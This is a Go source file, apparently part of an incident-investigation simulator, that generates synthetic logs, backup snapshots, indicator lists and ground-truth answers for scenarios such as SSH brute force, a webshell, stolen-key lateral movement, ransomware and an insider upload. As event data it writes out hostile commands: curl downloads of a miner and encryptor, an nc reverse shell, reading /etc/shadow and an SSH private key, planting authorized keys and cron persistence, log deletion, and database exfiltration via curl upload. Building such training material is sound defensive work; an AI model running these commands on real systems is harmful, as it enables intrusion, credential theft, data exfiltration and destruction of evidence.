package sim

import (
	"encoding/json"
	"fmt"
	"sort"
	"time"

	"github.com/Vasant18/inquest/graph"
)

var scenarios = map[string]func(g *gen){
	"ssh-bruteforce":     sshBruteforce,
	"webshell":           webshell,
	"stolen-key-lateral": stolenKeyLateral,
	"ransomware":         ransomware,
	"insider":            insider,
	"quiet":              func(*gen) {},
}

// attackStart is when an attack begins: after the first day, which is the baseline.
func (g *gen) attackStart(hours float64) time.Time {
	return g.at(hours).Add(time.Duration(g.rng.IntN(40)) * time.Minute)
}

func (g *gen) addUser(h, name string) { g.truth.Users = append(g.truth.Users, graph.UserID(h, name)) }
func (g *gen) addAddr(ip string)      { g.truth.Addresses = append(g.truth.Addresses, graph.IPID(ip)) }

// sshBruteforce: a password is guessed, the attacker downloads a miner into a
// hidden directory, runs it, becomes root, reads the password hashes and adds
// a cron entry. The miner beacons to a pool on the indicator list.
func sshBruteforce(g *gen) {
	const h, ip = "web1", "198.51.100.7"
	g.iocs = append(g.iocs, "ip,203.0.113.9,miner pool")
	t := g.attackStart(30)
	users := []string{"root", "admin", "deploy", "test", "oracle"}
	for i := 0; i < 13+g.rng.IntN(5); i++ {
		g.failedLogin(h, t, users[i%len(users)], ip, i%5 >= 3, true)
		t = t.Add(g.jitter(9*time.Second, 30))
	}
	t = t.Add(40 * time.Second)
	sh, ref := g.login(h, t, "deploy", ip, g.nextSes(h), "", true)
	g.truth.Initial = &ref
	g.addUser(h, "deploy")
	g.addUser(h, "root")
	g.addAddr(ip)
	g.addAddr("203.0.113.9")
	bash, _ := g.exec(t.Add(3*time.Second), sh, "/bin/bash", "-bash")
	curl, _ := g.exec(t.Add(time.Minute), bash, "/usr/bin/curl", "curl", "-o", "/tmp/.x/miner", "http://203.0.113.9/a")
	g.create(t.Add(time.Minute+time.Second), curl, "/tmp/.x/miner")
	chm, _ := g.exec(t.Add(2*time.Minute), bash, "/bin/chmod", "chmod", "+x", "/tmp/.x/miner")
	g.chmod(t.Add(2*time.Minute+time.Second), chm, "/tmp/.x/miner", 0o755)
	miner, _ := g.exec(t.Add(3*time.Minute), bash, "/tmp/.x/miner")
	bt := t.Add(4 * time.Minute)
	for i := 0; i < 12; i++ {
		g.connect(bt, miner, "203.0.113.9", 443)
		bt = bt.Add(g.jitter(time.Minute, 10))
	}
	g.sudo(h, t.Add(15*time.Minute), "deploy", "root", "/bin/bash", true)
	root, _ := g.execAs(t.Add(15*time.Minute+time.Second), bash, 0, "/bin/bash", "bash")
	cat, _ := g.exec(t.Add(17*time.Minute), root, "/bin/cat", "cat", "/etc/shadow")
	g.read(t.Add(17*time.Minute+time.Second), cat, "/etc/shadow")
	g.exposed(cat, graph.FileID(h, "/etc/shadow"))
	cr, _ := g.exec(t.Add(18*time.Minute), root, "/bin/sh", "sh", "-c", "echo '* * * * * root /tmp/.x/miner' > /etc/cron.d/miner")
	g.create(t.Add(18*time.Minute+time.Second), cr, "/etc/cron.d/miner")
	g.corrupts = true
}

// webshell: the web server's user runs a shell, becomes root through a sudo
// rule that is too loose, reads the password hashes, opens a reverse shell and
// adds an authorized key for root.
func webshell(g *gen) {
	const h = "web1"
	t := g.attackStart(28)
	w := g.worker
	w.mal = true
	sh, ref := g.exec(t, w, "/bin/sh", "sh", "-c", "id")
	g.truth.Initial = &ref
	g.addUser(h, "www-data")
	g.addUser(h, "root")
	g.addAddr("203.0.113.77")
	pw, _ := g.exec(t.Add(20*time.Second), sh, "/bin/cat", "cat", "/etc/passwd")
	g.read(t.Add(20*time.Second+time.Millisecond), pw, "/etc/passwd")
	g.sudo(h, t.Add(time.Minute), "www-data", "root", "/bin/cat /etc/shadow", true)
	sc, _ := g.execAs(t.Add(time.Minute+time.Second), sh, 0, "/bin/cat", "cat", "/etc/shadow")
	g.read(t.Add(time.Minute+2*time.Second), sc, "/etc/shadow")
	g.exposed(sc, graph.FileID(h, "/etc/shadow"))
	nc, _ := g.exec(t.Add(3*time.Minute), sh, "/usr/bin/nc", "nc", "203.0.113.77", "4444", "-e", "/bin/sh")
	g.connect(t.Add(3*time.Minute+time.Second), nc, "203.0.113.77", 4444)
	rs, _ := g.execAs(t.Add(4*time.Minute), nc, 0, "/bin/bash", "bash", "-i")
	ak, _ := g.exec(t.Add(6*time.Minute), rs, "/bin/sh", "sh", "-c", "echo ssh-rsa AAAAB3Nza attacker >> /root/.ssh/authorized_keys")
	g.write(t.Add(6*time.Minute+time.Second), ak, "/root/.ssh/authorized_keys")
	g.corrupts = true
}

// stolenKeyLateral: a login with a stolen key from an address on the indicator
// list, the key's private half read, an ssh hop to the database host, a dump,
// and a large upload.
func stolenKeyLateral(g *gen) {
	const ip = "198.51.100.50"
	g.iocs = append(g.iocs, "ip,"+ip+",operator infrastructure")
	t := g.attackStart(29)
	sh, ref := g.login("web1", t, "carol", ip, g.nextSes("web1"), "9fQxkT2b", true)
	g.truth.Initial = &ref
	g.addUser("web1", "carol")
	g.addUser("db1", "carol")
	g.addAddr(ip)
	g.addAddr("203.0.113.50")
	bash, _ := g.exec(t.Add(3*time.Second), sh, "/bin/bash", "-bash")
	cat, _ := g.exec(t.Add(time.Minute), bash, "/bin/cat", "cat", "/home/carol/.ssh/id_rsa")
	g.read(t.Add(time.Minute+time.Second), cat, "/home/carol/.ssh/id_rsa")
	g.exposed(cat, graph.FileID("web1", "/home/carol/.ssh/id_rsa"))
	ssh, _ := g.exec(t.Add(3*time.Minute), bash, "/usr/bin/ssh", "ssh", "carol@10.0.0.12")
	g.connect(t.Add(3*time.Minute+time.Second), ssh, "10.0.0.12", 22)
	g.truth.Reached = append(g.truth.Reached, graph.HostID("db1"))
	dt := t.Add(3*time.Minute + 3*time.Second)
	dsh, _ := g.login("db1", dt, "carol", "10.0.0.11", g.nextSes("db1"), "9fQxkT2b", true)
	dbash, _ := g.exec(dt.Add(3*time.Second), dsh, "/bin/bash", "-bash")
	dump, _ := g.exec(dt.Add(time.Minute), dbash, "/bin/sh", "sh", "-c", "mysqldump --all-databases | gzip > /var/tmp/db.sql.gz")
	g.create(dt.Add(time.Minute+time.Second), dump, "/var/tmp/db.sql.gz")
	up, _ := g.exec(dt.Add(5*time.Minute), dbash, "/usr/bin/curl", "curl", "-T", "/var/tmp/db.sql.gz", "https://203.0.113.50/up")
	g.connect(dt.Add(5*time.Minute+time.Second), up, "203.0.113.50", 443)
	for i := 0; i < 4; i++ {
		ref := g.conn(dt.Add(5*time.Minute+time.Duration(i*4)*time.Minute), g.host("db1"), 52000+i, "203.0.113.50", 443, "tcp", 30<<20, 4000)
		g.truth.Malicious = append(g.truth.Malicious, ref)
	}
	g.corrupts = true
}

// ransomware: a guessed password on the file server, sudo, logging stopped and
// logs removed, then 240 files encrypted across 8 directories with a note in
// each. Later snapshots are marked suspect, and the first one wrongly clean.
func ransomware(g *gen) {
	const h, ip = "files1", "198.51.100.99"
	t := g.attackStart(30)
	for i := 0; i < 14+g.rng.IntN(4); i++ {
		g.failedLogin(h, t, []string{"deploy", "admin", "root"}[i%3], ip, false, true)
		t = t.Add(g.jitter(8*time.Second, 30))
	}
	t = t.Add(30 * time.Second)
	sh, ref := g.login(h, t, "deploy", ip, g.nextSes(h), "", true)
	g.truth.Initial = &ref
	g.addUser(h, "deploy")
	g.addUser(h, "root")
	g.addAddr(ip)
	g.addAddr("203.0.113.60")
	bash, _ := g.exec(t.Add(3*time.Second), sh, "/bin/bash", "-bash")
	g.sudo(h, t.Add(2*time.Minute), "deploy", "root", "/bin/bash", true)
	root, _ := g.execAs(t.Add(2*time.Minute+time.Second), bash, 0, "/bin/bash", "bash")
	st := g.syslog(h, t.Add(4*time.Minute), "systemd", 1, "Stopped System Logging Service.")
	g.truth.Malicious = append(g.truth.Malicious, st)
	for i, p := range []string{"/var/log/auth.log", "/var/log/syslog"} {
		rm, _ := g.exec(t.Add(5*time.Minute+time.Duration(i)*time.Second), root, "/bin/rm", "rm", "-f", p)
		g.unlink(t.Add(5*time.Minute+time.Duration(i)*time.Second+time.Millisecond), rm, p)
	}
	curl, _ := g.exec(t.Add(7*time.Minute), root, "/usr/bin/curl", "curl", "-o", "/tmp/.enc/enc", "http://203.0.113.60/enc")
	g.create(t.Add(7*time.Minute+time.Second), curl, "/tmp/.enc/enc")
	enc, _ := g.exec(t.Add(9*time.Minute), root, "/tmp/.enc/enc", "/tmp/.enc/enc", "/srv/files")
	et := t.Add(10 * time.Minute)
	for d := 0; d < 8; d++ {
		for f := 0; f < 30; f++ {
			old := fmt.Sprintf("/srv/files/dept%d/doc%02d.docx", d, f)
			g.rename(et, enc, old, old+".locked")
			et = et.Add(g.jitter(500*time.Millisecond, 40))
		}
		g.create(et, enc, fmt.Sprintf("/srv/files/dept%d/HOW_TO_DECRYPT.txt", d))
	}
	g.corrupts = true
	g.ransom = true
}

// insider: a valid user, from the address he always uses, copies a sensitive
// directory into an archive and uploads it. No malware, no new address, and
// less than 50 MiB leaves.
func insider(g *gen) {
	const h = "app1"
	t := g.attackStart(36)
	sh, _ := g.login(h, t, "bob", "192.0.2.2", g.nextSes(h), "", true)
	g.addUser(h, "bob")
	g.addAddr("203.0.113.80")
	bash, _ := g.exec(t.Add(3*time.Second), sh, "/bin/bash", "-bash")
	tar, _ := g.exec(t.Add(time.Minute), bash, "/bin/tar", "tar", "czf", "/tmp/c.tgz", "/srv/app/customers")
	for i := 0; i < 25; i++ {
		g.read(t.Add(time.Minute+time.Duration(i+1)*100*time.Millisecond), tar, fmt.Sprintf("/srv/app/customers/c%02d.csv", i))
	}
	g.create(t.Add(2*time.Minute), tar, "/tmp/c.tgz")
	up, _ := g.exec(t.Add(4*time.Minute), bash, "/usr/bin/curl", "curl", "-T", "/tmp/c.tgz", "https://203.0.113.80/in")
	g.connect(t.Add(4*time.Minute+time.Second), up, "203.0.113.80", 443)
	ref := g.conn(t.Add(4*time.Minute+2*time.Second), g.host(h), 53000, "203.0.113.80", 443, "tcp", 22<<20, 3000)
	g.truth.Malicious = append(g.truth.Malicious, ref)
	g.logout(t.Add(8*time.Minute), sh, "bob", "192.0.2.2")
}

type snap struct {
	ID, Host, Asset string
	Time            time.Time
	// Bad is the truth: the snapshot holds the attacker's damage.
	Bad     bool
	Verdict string
	Notes   string
}

var assets = map[string]string{"web1": "/srv", "db1": "/var/lib/db", "app1": "/srv/app", "files1": "/srv/files"}

// finish writes the catalog and the indicator list and completes the truth.
func (g *gen) finish() {
	if len(g.first) > 0 {
		g.truth.Incident = true
		g.truth.Onset = map[string]time.Time{}
		for h, t := range g.first {
			g.truth.Onset[h] = t
		}
	}
	for i, h := range hostNames {
		for n := 0; n < 12; n++ {
			s := snap{Host: h, Asset: assets[h], Time: Start.Add(time.Duration(6*n)*time.Hour + time.Duration(10*(i+1))*time.Minute), Verdict: "clean", Notes: "scan found nothing"}
			s.ID = fmt.Sprintf("%s-%03d", h, 6*n)
			g.snaps = append(g.snaps, s)
		}
	}
	after := map[string]int{}
	for i := range g.snaps {
		s := &g.snaps[i]
		on, hit := g.truth.Onset[s.Host]
		if !hit || !g.corrupts || !s.Time.After(on) {
			continue
		}
		s.Bad = true
		g.truth.Unsafe = append(g.truth.Unsafe, s.ID)
		after[s.Host]++
		switch {
		case after[s.Host] == 1:
			s.Notes = "scan found nothing"
		case g.ransom && after[s.Host] >= 3:
			s.Verdict, s.Notes = "infected", "encrypted files found"
		default:
			s.Verdict, s.Notes = "suspect", "files changed since the last snapshot"
		}
	}
	if g.corrupts && len(g.truth.Onset) > 0 {
		g.truth.Recovery = map[string]string{}
		for h, on := range g.truth.Onset {
			best := "rebuild"
			var bt time.Time
			for _, s := range g.snaps {
				if s.Host == h && !s.Time.After(on.Add(-time.Hour)) && s.Time.After(bt) {
					best, bt = s.ID, s.Time
				}
			}
			g.truth.Recovery[h+" "+assets[h]] = best
		}
	}
	sort.Strings(g.truth.Direct)
	sort.Strings(g.truth.Exposed)
	sort.Strings(g.truth.Users)
	sort.Strings(g.truth.Addresses)
	cat := g.file("backups.jsonl", "backups", "")
	sort.SliceStable(g.snaps, func(a, b int) bool { return g.snaps[a].Time.Before(g.snaps[b].Time) })
	for _, s := range g.snaps {
		b, _ := json.Marshal(map[string]string{"id": s.ID, "host": s.Host, "asset": s.Asset, "time": s.Time.Format(time.RFC3339), "verdict": s.Verdict, "notes": s.Notes})
		cat.add(s.Time, string(b))
	}
	ind := g.file("indicators.csv", "ioc", "")
	ind.lines = append(ind.lines, entry{Start, "type,value,label"})
	for _, l := range append([]string{"ip,203.0.113.200,scanner farm", "domain,bad.example.net,phishing kit"}, g.iocs...) {
		ind.lines = append(ind.lines, entry{Start, l})
	}
}
